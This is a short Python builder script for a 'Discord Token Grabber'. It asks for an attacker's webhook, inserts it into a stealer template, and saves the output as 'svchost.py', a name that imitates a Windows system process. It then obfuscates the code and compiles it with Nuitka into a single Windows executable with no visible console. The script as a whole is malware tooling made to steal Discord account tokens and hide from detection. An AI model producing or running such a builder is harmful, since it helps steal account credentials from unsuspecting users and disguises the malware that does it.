from colorama import Fore, init
import subprocess

init(autoreset=True)

filename = ".\\svchost.py"

print(Fore.LIGHTBLUE_EX + "Discord Token Grabber Builder" + Fore.RESET)

WEBHOOK = input(Fore.LIGHTBLUE_EX + "[*] Enter webhook: " + Fore.RESET)
with open("src/src.py", 'r') as f:
    readed = f.read()

readed = readed.replace("%PUT_HERE_WEBHOOK%", WEBHOOK)

with open(filename, 'w') as f:
    f.write(readed)

print(Fore.LIGHTBLUE_EX + "Converting py to exe... wait" + Fore.RESET)
 
subprocess.call(['python', 'obfuscation.py', '--include_imports', '--input', filename])

subprocess.call(['python', '-m', 'nuitka', '--mode=onefile', '--zig', '--windows-console-mode=disable', '--remove-output', filename])

